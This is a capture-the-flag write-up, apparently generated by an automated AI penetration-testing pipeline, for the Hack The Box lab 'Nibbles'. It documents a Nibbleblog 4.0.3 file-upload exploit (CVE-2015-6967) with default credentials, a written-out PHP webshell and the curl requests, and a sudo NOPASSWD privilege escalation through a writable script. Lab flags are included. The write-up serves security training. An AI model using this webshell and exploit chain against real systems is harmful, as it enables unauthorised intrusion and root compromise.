# Nibbles (HTB machine 121)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T14:56:34Z, IP `10.129.137.175`
- **ArTeX task** 45
- **User flag** `a68c482dad932452941aad7e04a6c32c` — accepted
- **Root flag** `5410ec355b6e2d79d0dcc2663a6e15cb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 47 blobs referencing `10.129.137.175`.
- ArTeX task `45`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Nibbleblog 4.0.3 admin panel (default creds admin:nibbles) lets an authenticated user upload a .php file through the 'My Image' plugin; the file is stored and executed under /nibbleblog/content/private/plugins/my_image/, giving remote code execution as user nibbler (CVE-2015-6967). (finding #87, `arbitrary file upload (authenticated) leading to RCE`)
  - **high** — User nibbler may run /home/nibbler/personal/stuff/monitor.sh as root with NOPASSWD, but the script path is inside nibbler's own home; nibbler created the script with a payload that copied /root/root.txt, executed it via sudo, and obtained the root flag. (finding #88, `sudo misconfiguration - writable NOPASSWD script (privilege escalation)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.175 (host "Nibbles"), Apache/2.4.18 (Ubuntu), PHP-backed Nibbleblog. (finding #87)
- Software: Nibbleblog v4.0.3 "Coffee" (release 2014-04-01), confirmed from /nibbleblog/README. (finding #87)
- Endpoints: POST /nibbleblog/admin.php (login form); POST /nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image (upload; form field image, plus plugin, title, position, caption, image_resize, image_width, image_height, image_option); GET /nibbleblog/content/private/plugins/my_image/image.php?c=<cmd> (execution) (finding #87)
- Credentials: vendor-default admin:nibbles. (finding #87)
- Related defect on the same task (not merged here): finding #88 — writable NOPASSWD monitor.sh in /home/nibbler/personal/stuff/ enabling root escalation. (finding #87)
- Asset: 10.129.137.175 (host Nibbles, Linux; SSH:22, HTTP:80). (finding #88)
- Interface: local sudo policy (/etc/sudoers / /etc/sudoers.d/*). (finding #88)
- Principal: user nibbler (uid 1001). (finding #88)
- Writable privileged target: /home/nibbler/personal/stuff/monitor.sh (entire path under nibbler-writable home). (finding #88)
- Version note: distro/sudo version not individually fingerprinted in this run; the defect is policy-level, not version-dependent. (finding #88)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #87 (critical, `arbitrary file upload (authenticated) leading to RCE`) — Nibbleblog 4.0.3 admin panel (default creds admin:nibbles) lets an authenticated user upload a .php file through the 'My Image' plugin; the file is stored and executed under /nibbleblog/content/private/plugins/my_image/, giving remote code execution as user nibbler (CVE-2015-6967).**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.175 (host "Nibbles"), Apache/2.4.18 (Ubuntu), PHP-backed Nibbleblog. (2) Software: Nibbleblog v4.0.3 "Coffee" (release 2014-04-01), confirmed from /nibbleblog/README. (3) Endpoints: POST /nibbleblog/admin.php (login form); POST /nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image (upload; form field image, plus plugin, title, position, caption, image_resize, image_width, image_height, image_option); GET /nibbleblog/content/private/plugins/my_image/image.php?c=<cmd> (execution) (4) Credentials: vendor-default admin:nibbles. (5) Related defect on the same task (not merged here): finding #88 — writable NOPASSWD monitor.sh in /home/nibbler/personal/stuff/ enabling root escalation.
- **Attack path:** The Nibbleblog 4.0.3 installation at http://10.129.137.175/nibbleblog/ accepts an uploaded file through the admin "My Image" plugin (admin.php?controller=plugins&action=config&plugin=my_image) and saves it under /nibbleblog/content/private/plugins/my_image/ keeping the client-supplied filename and extension. Uploading image.php therefore places executable PHP inside the web root, yielding command execution as nibbler after logging in with the default credentials admin:nibbles.
- **Key reproduction steps:** (1) Confirm the version (optional but recommended): curl -sS --noproxy '*' http://10.129.137.175/nibbleblog/README | head -3 # => "====== Nibbleblog ======" / "Version: v4.0.3" (2) Authenticate with default credentials and store the session cookie: <redacted> -sS --noproxy '*' -c cookies.txt \ # => HTTP 302 (login success); Set-Cookie: <redacted>... (3) Upload a PHP webshell as image.php through the plugin config form: printf '<?php system($_REQUEST["c"]); ?>' > shell.php curl -sS --noproxy '*' -b cookies.txt \ 'http://10.129.137.175/nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image' # => response: alert("Changes has been saved successfully",3500); (The form fields were read from the plugin page itself, so the POST matches the application's expectations; the plugin emits a few Warning lines about image type but still saves the file.) (4) Execute commands via the uploaded script: curl -sS --noproxy '*' 'http://10.129.137.175/nibbleblog/content/private/plugins/my_image/image.php?c=id;hostname;whoami' # => uid=1001(nibbler) gid=1001(nibbler) groups=1001(nibbler) / Nibbles / nibbler (5) Read data / enumerate privesc (URL-encode the command): curl -sS --noproxy '*' --get --data-urlencode 'c=id; cat /home/nibbler/user.txt; echo ---SUDO---; sudo -n -l 2>&1' \ 'http://10.129.137.175/nibbleblog/content/private/plugins/my_image/image.php' Result: user flag <hex omitted> and (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh.
- **Outcome / measured impact:** Upload acceptance: 1 of 1 attempts. A single multipart POST with filename=image.php was accepted; the response contained alert("Changes has been saved successfully",3500); and the stored file was immediately retrievable. Path resolution: 1 of 3 candidate filenames existed. content/private/plugins/my_image/image.php returned 200 (57 bytes); .../shell.php and .../image.png.php returned 404 — confirming the uploaded file is stored verbatim under the attacker-chosen name image.php. Command execution: 2 of 2 distinct payloads executed. c=id;hostname;whoami returned uid=1001(nibbler) … / Nibbles / nibbler; c=id; cat /home/nibbler/user.txt; … sudo -n -l returned the user flag <hex omitted> plus the sudoers rule. Reach: web user → user flag read → root privesc rule enumerated. Executed live against the target (not lab/static).

**Finding #88 (high, `sudo misconfiguration - writable NOPASSWD script (privilege escalation)`) — User nibbler may run /home/nibbler/personal/stuff/monitor.sh as root with NOPASSWD, but the script path is inside nibbler's own home; nibbler created the script with a payload that copied /root/root.txt, executed it via sudo, and obtained the root flag.**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.175 (host Nibbles, Linux; SSH:22, HTTP:80). (2) Interface: local sudo policy (/etc/sudoers / /etc/sudoers.d/*). (3) Principal: user nibbler (uid 1001). (4) Writable privileged target: /home/nibbler/personal/stuff/monitor.sh (entire path under nibbler-writable home). (5) Version note: distro/sudo version not individually fingerprinted in this run; the defect is policy-level, not version-dependent.
- **Attack path:** On host Nibbles (10.129.137.175), the local user nibbler is granted (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh in sudoers, but that script path lives inside nibbler's own home directory (/home/nibbler is owned by nibbler:nibbler). Because the target of the privileged command is fully controlled by the unprivileged user, nibbler can substitute an arbitrary script at that exact path and have it executed as root without a password.
- **Key reproduction steps:** (1) Enumerate the sudo policy as nibbler: sudo -n -l → (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh (2) Confirm the privileged target is inside the user-writable home and that no monitor.sh exists there: ls -la /home/nibbler/ /home/nibbler/personal/stuff/ (/home/nibbler owned by nibbler:nibbler; the sudo rule's directory contained no script — the finding record documents the path as absent on this instance: ls: cannot access /home/nibbler/personal/stuff/: No such file or directory.) (3) Create the directory and drop an attacker script at the exact sudoers path: cat > /home/nibbler/personal/stuff/monitor.sh <<'EOF' #!/bin/bash chmod +x /home/nibbler/personal/stuff/monitor.sh (4) Execute the rule as root (no password, no TTY needed): sudo -n /home/nibbler/personal/stuff/monitor.sh (5) Read the exfiltrated root-only file: cat /home/nibbler/root.txt → <hex omitted> Executed over the webshell as a single request (quoted from the trace, step 20957):
- **Outcome / measured impact:** sudo -n -l for nibbler returned exactly 1 NOPASSWD rule, and it was the exploitable one (/home/nibbler/personal/stuff/monitor.sh); 1 of 1 privileged commands was attacker-writable. 1 of 1 exploitation attempts succeeded: the substituted script ran as root and produced the root-only flag <hex omitted> (32 hex chars) in /home/nibbler/root.txt. Reach: the 86-byte attacker script executed with effective UID 0 (proven by reading /root/root.txt, a file not readable by nibbler). Files touched were limited to /home/nibbler/personal/stuff/monitor.sh and /home/nibbler/root.txt — scope was deliberately kept minimal. Proof basis: executed live against the target through a PHP webshell; the exact commands and outputs are in the worker trace (steps 20949/20950 and 20957/20958).

### Privilege escalation

- **Finding #87 (critical) — Nibbleblog 4.0.3 admin panel (default creds admin:nibbles) lets an authenticated user upload a .php file through the 'My Image' plugin; the file is stored and executed under /nibbleblog/content/private/plugins/my_image/, giving remote code execution as user nibbler (CVE-2015-6967).:** The Nibbleblog 4.0.3 installation at http://10.129.137.175/nibbleblog/ accepts an uploaded file through the admin "My Image" plugin (admin.php?controller=plugins&action=config&plugin=my_image) and saves it under /nibbleblog/content/private/plugins/my_image/ keeping the client-supplied filename and extension. Uploading image.php therefore places executable PHP inside the web root, yielding command execution as nibbler after logging in with the default credentials admin:nibbles.
- **Finding #88 (high) — User nibbler may run /home/nibbler/personal/stuff/monitor.sh as root with NOPASSWD, but the script path is inside nibbler's own home; nibbler created the script with a payload that copied /root/root.txt, executed it via sudo, and obtained the root flag.:** On host Nibbles (10.129.137.175), the local user nibbler is granted (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh in sudoers, but that script path lives inside nibbler's own home directory (/home/nibbler is owned by nibbler:nibbler). Because the target of the privileged command is fully controlled by the unprivileged user, nibbler can substitute an arbitrary script at that exact path and have it executed as root without a password.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 121).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=45` has status `done`, completed `2026-11-26T15:00:24.289649+00:00`.
- Findings recorded for this task: 2 (finding IDs #87, #88).

### Source references

- Queue entry: `notes/queue.json` (id 121, slug `nibbles-121`, state `solved`, retired `true`).
- Task record: `data/tasks/45/` (9 files; task name `HTB Nibbles (10.129.137.175)`).
- Local ARTEX task DB findings: #87, #88.
- Captured transcripts: `data/transcripts/conv-88.jsonl`, `data/transcripts/conv-89.jsonl`, `data/transcripts/exp45-planner.jsonl`, `data/transcripts/exp45-worker-i594.jsonl`, `data/transcripts/exp45-worker-i601.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 47 blobs referencing `10.129.137.175`.
- Historical ARTEX run log: `.work/logs/box-121.log` (main checkout).
